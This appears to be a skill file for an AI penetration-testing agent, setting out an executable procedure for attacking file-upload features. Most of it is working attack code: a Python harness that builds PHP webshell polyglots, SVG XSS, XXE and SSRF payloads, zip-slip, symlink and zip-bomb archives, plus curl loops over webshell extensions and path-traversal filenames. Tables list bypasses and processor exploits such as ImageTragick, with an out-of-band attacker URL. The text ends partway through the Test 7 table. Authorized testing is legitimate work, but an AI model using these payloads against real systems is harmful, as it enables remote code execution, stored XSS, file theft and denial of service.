---
name: insecure-file-uploads
category: vulnerabilities
aliases: ["insecure-file-uploads"]
description: Executable file upload procedure covering validation-layer confusion, extension and filename bypass, polyglots, metadata, archives, image-processing attacks and direct-to-cloud flows, with per-test requests, a decision tree, the evidence bar and the platform handoff.
depends_on: []
---

# Insecure File Uploads

Upload surfaces are high risk: server-side execution (RCE), stored XSS, malware distribution, storage takeover and denial of service (DoS). Modern stacks mix direct-to-cloud uploads, background processors and CDNs, so authorization and validation must hold at every step, not only at the ingress form. The finding is never "the upload succeeded": it is what the pipeline does with the bytes after it accepts them.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| Extension allowlist | "The list covers every executable extension" | Stored path keeps `.phtml`, `.php7`, `.asp`, `.shtml`, `.jspx` | Extension matrix loop, then request the stored path |
| Content-Type check | "The declared type is the actual type" | Upload with a forged type is accepted, and the served type follows the file | Send PHP/HTML body as `image/jpeg` |
| Magic-byte validation | "A valid header means a valid file" | Polyglot passes the check and still carries a payload | Prepend `GIF89a` or `FF D8 FF` before the payload |
| Re-encoding destroys payloads | "Resizing and EXIF stripping rewrite the file" | Bytes survive in a comment or filler region of the served file | Upload, download, binary-diff, reproduce locally |
| Filename is a label | "The filename is metadata" | Traversal or truncation changes where the bytes land | Filename injection loop, then read back |
| Storage key is server-generated | "The client cannot name the object" | Client-supplied `key` or path reaches the bucket | Presigned POST with a traversal key |
| Upload auth equals file auth | "If you can upload, you were allowed to" | Stored URL is public, enumerable or cross-tenant | Fetch the URL logged out, then enumerate |
| Scanner completes before serving | "AV and CDR gate the file" | Download works while the scan is pending | Upload and request in a tight loop |
| Client-side validation | "The form enforces the rules" | A proxy bypasses every browser-side check | Replay the request directly with curl |
| Metadata is inert | "Only pixels are user input" | Caption, title or author renders in a page | Stamp metadata, upload, view the surface |
| Image decoder is safe | "The library only decodes" | A malformed file crashes the worker or leaks memory | Minimal-header probes, compare served outputs |
| CDN origin is isolated | "Uploads live on a cookieless domain" | The serving origin shares cookie scope or sits in the CSP allowlist | Check the final URL host against the app origin |
| Archive extraction is confined | "Unzip stays inside the upload directory" | A `../` entry or symlink escapes the extraction directory | Zip-slip archive, then request the escaped path |
| Resumable metadata is fixed | "The file is validated once at init" | Content-Type or filename changes at finalize | Swap metadata between init and complete |
| Processor sandbox | "The converter cannot reach the network" | The converter resolves or fetches an attacker URL | `oob_create`, embed the URL, poll `oob_hits` |

## Attack Surface

- Web, mobile and API uploads; direct-to-cloud (S3/GCS/Azure) presigned flows; resumable and multipart protocols (tus, S3 multipart)
- Image, document and media pipelines (ImageMagick/GraphicsMagick, Ghostscript, ExifTool, PDF engines, office converters, FFmpeg, libvips)
- Admin and bulk importers, archive uploads (zip/tar), report and template uploads, rich text with attachments
- Serving paths: application directly, object storage, CDN, email attachments, previews and thumbnails

## Discovery Signals

| Signal | Where to find | What it reveals |
|---|---|---|
| `multipart/form-data` in requests | Proxy history | Direct upload endpoint |
| `X-Amz-Algorithm` or `X-Goog-Signature` | Upload URLs | Presigned direct-to-cloud upload |
| `tus-resumable` header | Upload responses | Resumable protocol; test metadata swap between init and finalize |
| Thumbnails or previews differ from the original | Compare upload versus served file | Server-side transcoding pipeline (ImageMagick/FFmpeg/libvips) |
| `X-Content-Type-Options` absent | Download response | Browser MIME sniffing possible |
| `Content-Disposition: inline` | Download response | Browser renders the file directly; XSS surface |
| Same-origin serving, no CDN subdomain | Download URL | Uploaded file shares cookies and JS context with the app |
| `policy` and `signature` form fields | Hidden form fields | S3 POST policy; decode the base64 policy to find allowed types and keys |
| `.php-fpm` or `X-Powered-By: PHP` | Server headers | PHP execution; test `.phtml`, `.phar`, `.user.ini` |
| `Server: IIS` or `X-AspNet-Version` | Server headers | Test `.asp`, `.aspx`, `.config`, `.ashx` |
| Rich text editor (Trix, CKEditor, TinyMCE) | Page source | Embedded attachment uploads with separate sanitization paths |
| Import or export features | Application UI | Deserialization path; test archive traversal and XML injection |
| Video re-encoding (different resolution or codec) | Compare uploaded versus served video | FFmpeg on the server; test HLS playlist injection for SSRF and local file read |
| `CarrierWave`, `Paperclip`, `Active Storage` | Ruby gem dependencies | The framework auto-defines a `remote_<field>_url=` setter; SSRF through deserialization |
| Profile photo or avatar endpoint | User settings | Often a separate pipeline from main uploads, with weaker validation |
| Graffiti, drawing or canvas save | Rich UI features | Custom binary format upload; may eval the response or proxy through the app origin |

## Reconnaissance

Surface map:
- Endpoints and fields: upload, file, avatar, image, attachment, import, media, document, template
- Direct-to-cloud params: `key`, `bucket`, `acl`, `Content-Type`, `Content-Disposition`, `x-amz-meta-*`, `cache-control`
- Resumable APIs: create/init, upload/chunk, complete/finalize; check whether metadata or headers can be altered late
- Background processors: thumbnails, PDF to image, virus-scan queues; identify timing and status transitions

Capability probes (all four in one round):
- Small probe files of each claimed type; diff the resulting `Content-Type`, `Content-Disposition` and `X-Content-Type-Options` on download
- Magic bytes versus extension: JPEG/GIF/PNG headers; a mismatch reveals reliance on extension or MIME sniffing
- SVG/HTML probe: does it render inline (`text/html` or `image/svg+xml`) or download as an attachment?
- Archive probe: a simple zip with nested path-traversal entries and a symlink to detect extraction rules

## Recon sequence

1. **Map the pipeline** - client, ingress, storage, processors, serving. Note where validation and auth actually happen.
2. **Identify allowed types** - size limits, filename rules, storage keys, and who serves the content.
3. **Collect baselines** - capture the resulting URLs and headers for legitimate uploads of each type.
4. **Probe transcoding** - upload minimal-header files (GIF header with no LZW data, PNG IHDR plus IEND, JPEG SOI plus EOI) and compare outputs to detect uninitialized memory leaks.
5. **Exercise bypass families** - extension games, MIME and content type, magic bytes, polyglots, metadata payloads, archive structure.
6. **Test every serving context** - the same file through an image tag, direct navigation, XHR plus blob URL, and embed/object: each has different MIME handling.
7. **Check pipeline parity** - upload the same tagged file (EXIF GPS, PDF metadata) to every upload surface on the target and verify stripping is consistent.
8. **Validate execution** - can the uploaded content execute on the server or the client?

## Decision tree

```
upload response
|-- accepted, stored URL returned
|   |-- served Content-Type and handler follow the filename extension
|   |   +-- extension bypass family (Test 2); if the server executes, it is RCE
|   |-- served Content-Type follows the uploaded type or is sniffed
|   |   +-- content-type confusion and polyglot family (Test 3, Test 11)
|   |-- server re-encodes the file (size, format, metadata stripped)
|   |   |-- payload bytes survive in the served file
|   |   |   +-- carve the payload into the surviving region (Test 3)
|   |   +-- payload gone, pixels only
|   |       +-- pivot: pipeline itself is the attack surface (Test 6, Test 7)
|   |-- stored path echoes the supplied filename
|   |   +-- filename injection family (Test 4)
|   +-- direct-to-cloud (presigned policy or PUT)
|       +-- policy or key controls are client-side (Test 9, Test 12)
|-- rejected with a validation message
|   |-- says which layer rejected (extension, type, magic, size)
|   |   +-- attack the orthogonal axis: type check passed means extension is free
|   +-- generic rejection
|       +-- replay the raw multipart body from the capture and vary one field (Test 2)
+-- upload starts a processor job
    |-- status endpoint, thumbnail or preview produced
    |   +-- artifact inspection: SSRF, file read, memory leak (Test 7)
    +-- scan or CDR window before the file becomes available
        +-- race the retrieval (Test 10)
```

## Upload harness

Save this once; every block below runs `exec(open("/tmp/obs_upload.py").read())`. It builds
multipart bodies, uploads, and fingerprints the served bytes with stdlib only.

```bash
cat > /tmp/obs_upload.py <<'PY'
import hashlib, io, json, os, re, stat, time, urllib.error, urllib.request, uuid, zlib

BASE = os.environ.get("OBS_UPLOAD", "https://target.example/api/upload")
UA = {"User-Agent": os.environ.get("UA", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36")}

def multipart(fields, filename, content, content_type="application/octet-stream", field="file"):
    b = "----obs" + uuid.uuid4().hex
    out = b""
    for k, v in (fields or {}).items():
        out += ('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n'
                % (b, k, v)).encode()
    out += ('--%s\r\nContent-Disposition: form-data; name="%s"; filename="%s"\r\n'
            'Content-Type: %s\r\n\r\n' % (b, field, filename, content_type)).encode()
    out += content + b"\r\n" + ("--%s--\r\n" % b).encode()
    return "multipart/form-data; boundary=" + b, out

def upload(content, filename="probe.bin", content_type="application/octet-stream",
           url=None, fields=None, headers=None, method="POST", timeout=90.0):
    ctype, body = multipart(fields, filename, content, content_type)
    req = urllib.request.Request(url or BASE, data=body, method=method,
                                 headers={"Content-Type": ctype, **UA, **(headers or {})})
    t0 = time.monotonic()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw, code, hdrs = r.read(), r.status, dict(r.headers)
    except urllib.error.HTTPError as e:
        raw, code, hdrs = e.read(), e.code, dict(e.headers or {})
    except Exception as e:
        return {"status": 0, "err": repr(e), "ms": int((time.monotonic() - t0) * 1000)}
    out = {"status": code, "sha": hashlib.sha256(content).hexdigest()[:16],
           "sent": len(content), "got": len(raw), "ms": int((time.monotonic() - t0) * 1000),
           "ct": hdrs.get("Content-Type", ""), "raw": raw}
    text = raw.decode("utf-8", "replace")
    m = re.search(r'"(?:url|path|location|download_url|file_url)"\s*:\s*"([^"]+)"', text)
    out["stored"] = m.group(1) if m else hdrs.get("Location", "")
    return out

def fetch(url, headers=None, timeout=60.0):
    req = urllib.request.Request(url, headers={**UA, **(headers or {})})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw, code, hdrs = r.read(), r.status, dict(r.headers)
    except urllib.error.HTTPError as e:
        raw, code, hdrs = e.read(), e.code, dict(e.headers or {})
    return {"status": code, "sha": hashlib.sha256(raw).hexdigest()[:16], "len": len(raw),
            "ct": hdrs.get("Content-Type", ""), "cd": hdrs.get("Content-Disposition", ""),
            "nosniff": hdrs.get("X-Content-Type-Options", ""), "raw": raw}

def fmt(d):
    return " ".join("%s=%s" % (k, d[k]) for k in
                    ("status", "sha", "sent", "got", "ms", "ct", "stored") if k in d)

# --- payload builders -------------------------------------------------------
def gif_php(marker=b"OBS-PHP"):
    return b"GIF89a" + b"<?php echo '" + marker + b"'; ?>" + b"<?php echo 7*7; ?>"

def gif_js(js=b"alert(document.domain)"):
    return b"GIF89a/*<html><script>" + js + b"</script>*/"

def png_min(w=1, h=1):
    def chunk(t, d):
        return len(d).to_bytes(4, "big") + t + d + zlib.crc32(t + d).to_bytes(4, "big")
    ihdr = w.to_bytes(4, "big") + h.to_bytes(4, "big") + bytes([8, 2, 0, 0, 0])
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"IEND", b"")

def png_text(text=b"<script>alert(1)</script>"):
    def chunk(t, d):
        return len(d).to_bytes(4, "big") + t + d + zlib.crc32(t + d).to_bytes(4, "big")
    ihdr = (1).to_bytes(4, "big") + (1).to_bytes(4, "big") + bytes([8, 2, 0, 0, 0])
    t = b"Comment\x00" + text
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"tEXt", t) + chunk(b"IEND", b"")

def jpeg_min():
    return b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00" + b"\xff\xd9"

def jpeg_comment(text=b"<script>alert(1)</script>"):
    return (b"\xff\xd8" + b"\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00" +
            b"\xff\xfe" + (len(text) + 2).to_bytes(2, "big") + text + b"\xff\xd9")

def svg_xss(js=b"alert(document.domain)"):
    return (b'<svg xmlns="http://www.w3.org/2000/svg" width="120" height="40" '
            b'onload="' + js + b'"><text x="4" y="24">x</text></svg>')

def svg_xxe(url):
    return (b'<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY x SYSTEM "' + url.encode() +
            b'">]><svg xmlns="http://www.w3.org/2000/svg" width="120" height="40">' +
            b'<text x="4" y="24">&x;</text></svg>')

def svg_ssrf(url):
    return (b'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" '
            b'width="120" height="40"><image xlink:href="' + url.encode() +
            b'" width="120" height="40"/></svg>')

def zip_slip(entry="../../../tmp/obs_slip.txt", payload=b"OBS-SLIP\n"):
    buf = io.BytesIO()
    import zipfile
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(entry, payload)
        z.writestr("benign.txt", b"ok\n")
    return buf.getvalue()

def zip_symlink(target="/etc/passwd"):
    buf = io.BytesIO()
    import zipfile
    with zipfile.ZipFile(buf, "w") as z:
        i = zipfile.ZipInfo("link")
        i.create_system = 3
        i.external_attr = (stat.S_IFLNK | 0o777) << 16
        z.writestr(i, target)
    return buf.getvalue()

def zip_bomb(total=50_000_000):
    buf = io.BytesIO()
    import zipfile
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("bomb.bin", b"\x00" * total)
    return buf.getvalue()

def note(path, line):
    with open(path, "a") as fh:
        fh.write(line.rstrip() + "\n")
PY
```

Evidence rule: every upload row records the sent sha256, the response status, the stored
URL, and the served headers. `record_fact` gets the one-line version.

## Test 1: Baseline upload and download capture

One benign file per type, then the served bytes. The served header set decides every later
test: `Content-Type`, `Content-Disposition`, `X-Content-Type-Options`, and whether the
pipeline rewrote the file.

```bash
T=https://target.example
printf 'GIF89a' > /tmp/benign.gif
curl -sS -D /tmp/up.h -o /tmp/up.body -w 'upload status=%{http_code} len=%{size_download}\n' \
  -F 'file=@/tmp/benign.gif;type=image/gif' "$T/api/upload"
grep -iE '^(location|content-type|x-amz|x-goog|etag):' /tmp/up.h
STORED=$(python3 -c 'import json,sys;d=json.load(open("/tmp/up.body"));print(d.get("url") or d.get("path") or "")')
curl -sS -D /tmp/dl.h -o /tmp/dl.bin -w 'download status=%{http_code} len=%{size_download}\n' "$STORED"
grep -iE '^(content-type|content-disposition|x-content-type-options|content-security-policy):' /tmp/dl.h
sha256sum /tmp/benign.gif /tmp/dl.bin
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_upload.py").read())
benign = b"GIF89a" + b"\x00" * 16
up = upload(benign, filename="probe.gif", content_type="image/gif")
print("upload:", fmt(up), "url:", up.get("stored"))
if up.get("stored"):
    dl = fetch(urllib.parse.urljoin(BASE, up["stored"]))
    print("download:", fmt(dl), "cd:", repr(dl["cd"]), "nosniff:", repr(dl["nosniff"]))
    print("bytes changed by pipeline:", dl["sha"] != up["sha"])
    note("/tmp/upload_log.tsv", "baseline\t%s\t%s" % (fmt(up), fmt(dl)))
PY
```

Interpretation:
- Same sha on download means no re-encode: payload bytes that survive upload survive serving.
- Different sha means a processor rewrote the file; the next step is Test 6 (survival diff), not a payload retry.
- No `X-Content-Type-Options: nosniff` plus `Content-Disposition: inline` is the sniffing/XSS precondition, not the finding.
- A `Content-Type: application/octet-stream` and `attachment` on everything is a real mitigation; do not claim XSS from it.

Also check the capture before re-sending: `traffic_search` with `host` and `body_contains="multipart/form-data"` finds the upload request, and `traffic_get` with the row `id` returns the raw pair, including any token the form carries.

## Test 2: Extension bypass

The matrix is per runtime; probe each row and record which one the server answers with its
own handler.

| Server/runtime | Executable extensions | Double extension | Null byte | Case tricks | Config overrides |
|---|---|---|---|---|---|
| Apache + mod_php | `.php`, `.php5`, `.php7`, `.phtml`, `.pht` | `shell.php.jpg` when `AddHandler` is active | `shell.php%00.jpg` (legacy) | `.pHp`, `.PhAR` | `.htaccess` (`AddType`/`AddHandler`), `.user.ini` (`auto_prepend_file`) |
| Nginx + PHP-FPM | `.php` per location block | Depends on `security.limit_extensions` | N/A on modern | Case sensitive on Linux | `.user.ini` if PHP-FPM reads it per directory |
| IIS + ASP.NET | `.asp`, `.aspx`, `.ashx`, `.asmx`, `.config` | `shell.asp;.jpg` (semicolon truncation) | `shell.asp%00.jpg` (IIS6) | `.aSp`, `.AsPx` (IIS is case-insensitive) | `web.config` (MIME mappings, handlers) |
| Tomcat/Java | `.jsp`, `.jspx`, `.jspa`, `.war` | `shell.jsp.jpg` if the default servlet serves it | N/A | `.JsP` on Windows | Deploy `.war` through a management upload |
| Node.js (Express) | `.js`, `.mjs` if `static` serves from the upload directory | N/A (no built-in execution mapping) | N/A | N/A | `package.json` in the upload directory can affect module resolution |
| Python (Django/Flask) | `.py` if WSGI is misconfigured | N/A | N/A | N/A | N/A (execution needs an explicit route) |
| Ruby on Rails | `.erb`, `.rb` if served by the asset pipeline | N/A | N/A | N/A | N/A |
| Cloudflare Workers / Lambda@Edge | N/A (no filesystem execution) | N/A | N/A | N/A | Override `Content-Type` through metadata for inline HTML rendering |

```bash
T=https://target.example
printf 'GIF89a<?php echo 7*7; ?>' > /tmp/shell.gif
for fn in shell.php shell.php.jpg shell.phtml shell.pht shell.php5 shell.php7 \
          shell.pHp shell.PhAr "shell.asp;.jpg" shell.aspx shell.ashx shell.jspx \
          shell.shtml shell.svg shell.html; do
  code=$(curl -sS -o /tmp/x.body -D /tmp/x.h -w '%{http_code}' \
    -F "file=@/tmp/shell.gif;type=image/gif;filename=$fn" "$T/api/upload")
  loc=$(grep -i '^location:' /tmp/x.h | tr -d '\r' | cut -d' ' -f2-)
  printf '%-18s status=%s stored=%s\n' "$fn" "$code" "${loc:-$(head -c 120 /tmp/x.body)}"
done
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_upload.py").read())
exts = ["php", "php5", "php7", "phtml", "pht", "phar", "asp", "aspx", "ashx",
        "jsp", "jspx", "war", "shtml", "svg", "html", "htm"]
for ext in exts:
    up = upload(gif_php(), filename="shell." + ext, content_type="image/gif")
    print("%-6s %s stored=%s" % (ext, fmt(up), up.get("stored", "")[-60:]))
PY
```

Follow-through: request the stored path and read the body. A PHP shell that is stored as
`.php` but served as `text/plain` is not execution; a shell whose response contains `49`
(the `7*7` marker) is. For IIS, `shell.asp;.jpg` and `shell.asp/` (path-info) are the two
separators to try; for Apache, test whether the double extension is handled by `AddHandler`
(the first extension wins) or by `mod_mime` last-extension matching.

## Test 3: Content-Type confusion, magic bytes and polyglots

| Attack | Upload Content-Type | Served Content-Type | Impact | Condition |
|---|---|---|---|---|
| SVG XSS | `image/svg+xml` | `image/svg+xml` | Stored XSS through script or event handlers | Served inline without a CSP sandbox |
| HTML sniffing | `image/jpeg` | `image/jpeg` with no `nosniff` | Browser sniffs HTML from a polyglot; script runs | Missing `X-Content-Type-Options: nosniff` |
| Content-Type override in a presigned URL | Attacker sets `text/html` | `text/html` | HTML/JS executes from the storage origin | Presigned upload does not force the type server side |
| Content-Disposition swap | `application/pdf` | `application/pdf; inline` | PDF JS execution, phishing overlays | `inline` instead of `attachment` |
| Flash substring match | Any containing `application/x-shockwave-flash` | Reflected into the header | SWF execution bypassing origin checks | Legacy; Flash substring-matched the type |
| MIME parameter injection | `image/png; charset=text/html` | Reflected as-is | Parser differential between server and browser | Server reflects the upload type without sanitizing parameters |
| E2EE client trust | Sender-supplied MIME | Client trusts the sender value | Client renders a dangerous format | E2EE shifts validation client side; no server sanitization |
| Blob URL escalation | `image/gif` | `image/gif` correctly set | XHR reads bytes, creates a `blob:text/html` URL, script runs | Polymorphic image plus a JS blob trick bypasses even a correct type |

```bash
T=https://target.example
# forged type on an obviously non-image body
curl -sS -o /tmp/ct1 -w 'forged jpeg status=%{http_code}\n' -D /tmp/ct1.h \
  -F 'file=@/tmp/shell.gif;type=image/jpeg;filename=probe.jpg' "$T/api/upload"
# parameter-bearing type
curl -sS -o /tmp/ct2 -w 'param type status=%{http_code}\n' -D /tmp/ct2.h \
  -F 'file=@/tmp/shell.gif;type=image/png; charset=text/html;filename=probe.png' "$T/api/upload" || true
grep -i '^content-type:' /tmp/ct1.h /tmp/ct2.h
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_upload.py").read())
cases = [
    ("html_as_jpeg", b"<html><script>alert(document.domain)</script></html>", "probe.jpg", "image/jpeg"),
    ("gifjs",        gif_js(),                    "probe.gif", "image/gif"),
    ("pngtext",      png_text(),                  "probe.png", "image/png"),
    ("jpegcomment",  jpeg_comment(),              "probe.jpg", "image/jpeg"),
    ("mimeparam",    gif_js(),                    "probe.png", "image/png; charset=text/html"),
]
for name, data, fn, ct in cases:
    up = upload(data, filename=fn, content_type=ct)
    served = fetch(urllib.parse.urljoin(BASE, up["stored"])) if up.get("stored") else {}
    print("%-12s %s | served ct=%r cd=%r nosniff=%r" % (
        name, fmt(up), served.get("ct"), served.get("cd"), served.get("nosniff")))
PY
```

Polyglot construction, which is what defeats magic-byte and decode validation at the same time:

| Format | Construction | Validation bypass | Impact |
|---|---|---|---|
| GIF89a + JS | `GIF89a/*<html><script>...</script>`: the GIF ignores the comment, the HTML `/*` opens a JS comment over the binary garbage | Passes magic-byte checks, libmagic and image decoders | XSS when the browser sniffs, or through a blob URL |
| PNG + HTML | HTML payload in `tEXt`/`iTXt` chunks; IHDR and IDAT remain valid | Passes PNG decode and magic-byte validation | XSS by direct navigation or XHR plus blob |
| JPEG + HTML | HTML in a COM or EXIF APP1 segment before the scan data | Passes the JPEG magic `FF D8` and decoder validation | XSS, less reliable because binary garbage precedes the payload |
| PHAR + image | Valid image header wrapping a PHP Phar archive with serialized metadata | Passes image type checks; the PHP `phar://` wrapper triggers deserialization on `file_exists()` | RCE through PHP object injection; any filesystem function is a sink |
| SVG + JS | Standard SVG with `script`, `onload`, or `foreignObject` embedding HTML | Passes XML/SVG validators; is valid SVG | XSS when served as `image/svg+xml` inline |
| AVI + HLS | `.m3u8` HLS playlist embedded inside an AVI container as a text stream | Passes video format validation as a valid AVI | SSRF and local file read through the FFmpeg HLS demuxer |
| imagejs (GIF/BMP/WebP + JS) | Image bytes whose header parses as JS no-ops; the remainder is executable JS | Passes image validation and `eval()` parses it as valid JavaScript | XSS when the response is eval'd by client-side code |
| ZIP + HTML | HTML file as the first entry in a ZIP some browsers render | Passes archive validation | XSS in contexts that unpack and serve ZIP entries |

The polyglot must be valid for both consumers. Verify both properties locally before
uploading: the image decoder must accept it (left exactly as the server's check does) and
the second consumer must execute it (browser, PHP, FFmpeg). A file that is only "mostly an
image" fails the first check, and the upload rejection then says nothing about the payload.

## Test 4: Filename and path injection

| Technique | Payload | Impact | Target |
|---|---|---|---|
| Path traversal | `../../../etc/passwd` or `%2e%2e%2f` | Arbitrary file write or read outside the upload directory | Any app that writes the supplied filename without sanitization |
| URL-encoded traversal | `%2e%2e%5c` (`..\` for Windows) | Bypasses naive `../` substring filters | Windows clients and servers processing attachments |
| Null byte truncation | `shell.php%00.jpg` | Truncates at the null; the server stores `.php` and validation saw `.jpg` | Legacy PHP (before 5.3.4), old Java, C-based validators |
| CRLF in filename | `file%0d%0aSet-Cookie:+evil=1.jpg` | Header injection when the filename is reflected in `Content-Disposition` | Servers that reflect the filename in response headers |
| XSS in filename display | `"><img src=x onerror=alert(1)>.jpg` | Stored XSS when the filename renders unescaped | Admin panels, file browsers, notification emails |
| Unicode normalization | a two-dot leader (U+2024, bytes `e2 80 a4`) before `.php`, or fullwidth characters | Bypasses an extension blocklist after NFKC normalization | Apps that normalize after validation |
| Overlong UTF-8 | `%c0%ae%c0%ae/` (overlong `../`) | Bypasses ASCII-only path filters | Legacy C and Java parsers that decode overlong sequences |
| Windows reserved names | `CON`, `NUL`, `AUX`, `LPT1` | Denial of service or unexpected behaviour on Windows | Windows-hosted applications |
| Trailing dots or spaces | `shell.php.` or `shell.php ` | Windows strips trailing dots and spaces, storing `shell.php` | Windows servers; bypasses checks that see the dot or space |
| Semicolon truncation | `shell.asp;.jpg` | IIS treats the semicolon as a path parameter separator and executes `.asp` | IIS 6/7 with classic ASP |
| Regex-extracted filename traversal | `![img](/uploads/aaa.../../../etc/passwd)` in markdown | A regex `(?<file>.*?)` captures the traversal and it reaches the filesystem | Markdown and BBCode processors resolving embedded references |

```bash
T=https://target.example
for fn in "../../../../tmp/obs_slip.txt" "..%2f..%2fobs_slip.txt" "..%5c..%5cobs_slip.txt" \
          "shell.php%00.jpg" "shell.php." "shell.php " "CON" "..%c0%ae%c0%ae/obs_slip.txt" \
          "..::..::obs_slip.txt" '"><img src=x onerror=alert(1)>.gif'; do
  code=$(curl -sS -o /tmp/fn.body -D /tmp/fn.h -w '%{http_code}' \
    -F "file=@/tmp/benign.gif;type=image/gif;filename=$fn" "$T/api/upload")
  echo "== $fn status=$code"
  grep -iE '^(location|content-disposition):' /tmp/fn.h | tr -d '\r'
done
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_upload.py").read())
names = ["../../../../tmp/obs_slip.txt", "..%2f..%2fobs_slip.txt", "..%5c..%5cobs_slip.txt",
         "shell.php%00.jpg", "shell.php.", "shell.php ", "..%c0%ae%c0%ae/obs_slip.txt",
         "..::..::obs_slip.txt", "probe\xe2\x80\xa4.php"]
for fn in names:
    up = upload(b"GIF89aOBS-SLIP\n", filename=fn, content_type="image/gif")
    print("%-34r %s" % (fn, fmt(up)))
    note("/tmp/upload_log.tsv", "filename\t%r\t%s" % (fn, fmt(up)))
PY
```

Read-back for a write primitive: if the filename was stored with a traversal, request the
guessed location (`/tmp/obs_slip.txt` through an LFI or a static path) or probe the upload
directory (`/uploads/obs_slip.txt`). A stored path that normalizes away the traversal is a
server-side sanitizer working; a stored path that still contains `..` is a finding only
when the file lands outside the intended directory, proved by reading it.

## Test 5: Archive attacks

```bash
T=https://target.example
# zip slip: a strip path plus a benign sibling, so extraction success is visible
curl -sS -o /tmp/z1 -w 'zip_slip status=%{http_code}\n' \
  -F 'file=@/tmp/slip.zip;type=application/zip' "$T/api/import"
# symlink entry pointing outside the extraction directory
curl -sS -o /tmp/z2 -w 'zip_symlink status=%{http_code}\n' \
  -F 'file=@/tmp/link.zip;type=application/zip' "$T/api/import"
# compression-ratio bomb: size check sees the compressed object
curl -sS -o /tmp/z3 -w 'zip_bomb status=%{http_code} total=%{time_total}\n' \
  -F 'file=@/tmp/bomb.zip;type=application/zip' "$T/api/import"
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_upload.py").read())
open("/tmp/slip.zip", "wb").write(zip_slip())
open("/tmp/link.zip", "wb").write(zip_symlink())
open("/tmp/bomb.zip", "wb").write(zip_bomb())
for name, path in (("slip", "/tmp/slip.zip"), ("symlink", "/tmp/link.zip"), ("bomb", "/tmp/bomb.zip")):
    data = open(path, "rb").read()
    up = upload(data, filename=path.split("/")[-1], content_type="application/zip",
                url="https://target.example/api/import")
    print(name, "sent=%d compressed=%d %s" % (len(data), len(zip_bomb()) if name != "bomb" else len(data), fmt(up)))
PY
```

Proof discipline for archives:
- Zip slip is proved by reading the escaped file (through a static path, an LFI, or the
  target's own download feature), not by the upload status.
- Symlink-in-zip is proved when a subsequent extraction reads through the link (for
  example an image processor resizing `/etc/passwd` as if it were the uploaded image).
- A bomb is proved with a bounded request that fails or times out on the server while the
  compressed size stayed under the limit; do not try to exhaust a production host. Cap the
  decompressed size and stop when the service degrades.
- Nested zips and a second-level archive can defeat a single-pass scanner; only test if
  the extraction has a clear safety boundary.

## Test 6: Metadata abuse and pipeline parity

Metadata is attacker-controlled text inside a file that passes every validation focused on
pixels: IPTC captions, EXIF GPS, XMP, PDF document properties, Office core properties. It
is also how you detect what the pipeline strips.

```bash
# operator path: exiftool sets exact IPTC and GPS fields (not in the image)
exiftool -overwrite_original \
  -IPTC:Caption-Abstract='"><script>alert(document.domain)</script>' \
  -EXIF:GPSLatitude='51 30 26.9' -EXIF:GPSLatitudeRef=N \
  -EXIF:GPSLongitude='0 7 39.7' -EXIF:GPSLongitudeRef=W /tmp/probe.jpg
# in-image fallback: python3 standard library stamps PNG tEXt and JPEG COM
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_upload.py").read())
open("/tmp/meta.png", "wb").write(png_text(b'"><script>alert(document.domain)</script>'))
open("/tmp/meta.jpg", "wb").write(jpeg_comment(b'"><script>alert(document.domain)</script>'))
for path, fn, ct in (("/tmp/meta.png", "meta.png", "image/png"),
                     ("/tmp/meta.jpg", "meta.jpg", "image/jpeg")):
    data = open(path, "rb").read()
    up = upload(data, filename=fn, content_type=ct)
    dl = fetch(urllib.parse.urljoin(BASE, up["stored"])) if up.get("stored") else {}
    keep = (b"alert(document.domain)" in dl.get("raw", b""))
    print(fn, fmt(up), "| metadata survived pipeline:", keep)
    note("/tmp/upload_log.tsv", "metadata\t%s\tsurvived=%s" % (fn, keep))
PY
```

Pipeline parity: take the same tagged file and upload it to every surface (profile avatar,
support attachment, admin importer, partner portal, comment attachment), then read back the
served bytes and compare the metadata presence and the served headers. Stripping on one
surface does not mean stripping on the others; a support community or admin panel often
uses a different pipeline.

Render check: the caption or title must reach a page a third party views. Stamp a unique
marker, find the surface that renders it, and verify encoding at output, not at upload. A
marker rendered in your own preview is self-XSS until a second principal sees it.

## Test 7: Server-side processing attacks

The processing library is the attack surface: a re-encoder that reads attacker-controlled
references can fetch URLs, read files, or execute through its own delegates.

| Library | Attack vector | Payload | Impact |
|---|---|---|---|
| ImageMagick (all) | SVG/MVG/MSL delegate execution | SVG with `<image xlink:href="http://attacker/canary">` or MSL with `url:` references | SSRF, local file read; `policy.xml` may mitigate but is often misconfigured |
| ImageMagick (CVE-2016-3714, ImageTragick) | Shell command through a delegate | `push graphic-context`, `viewbox 0 0 640 480`, `fill 'url(https://<oob>/x)'`, `pop graphic-context` | RCE through shell metacharacters in delegates |
| ImageMagick (parameter injection, CVE-2022-21831) | Wrapper-to-CLI flag injection | `-write /tmp/shell.php` or `ephemeral:`/`pango:` prefixes in transformation parameters | RCE or file write through Active Storage, Paperclip or the image_processing gem |
| GD Library (PHP) | Integer overflow in `imagecreatefromstring()` | Input over 2GB causes size truncation; a negative length bypasses a bounds check | Stack buffer overflow, heap leak, server memory disclosure |
| Pillow (Python) | Decompression bomb, crafted TIFF/ICO | Nested IFDs, huge declared dimensions with minimal data | Denial of service, possible memory disclosure |
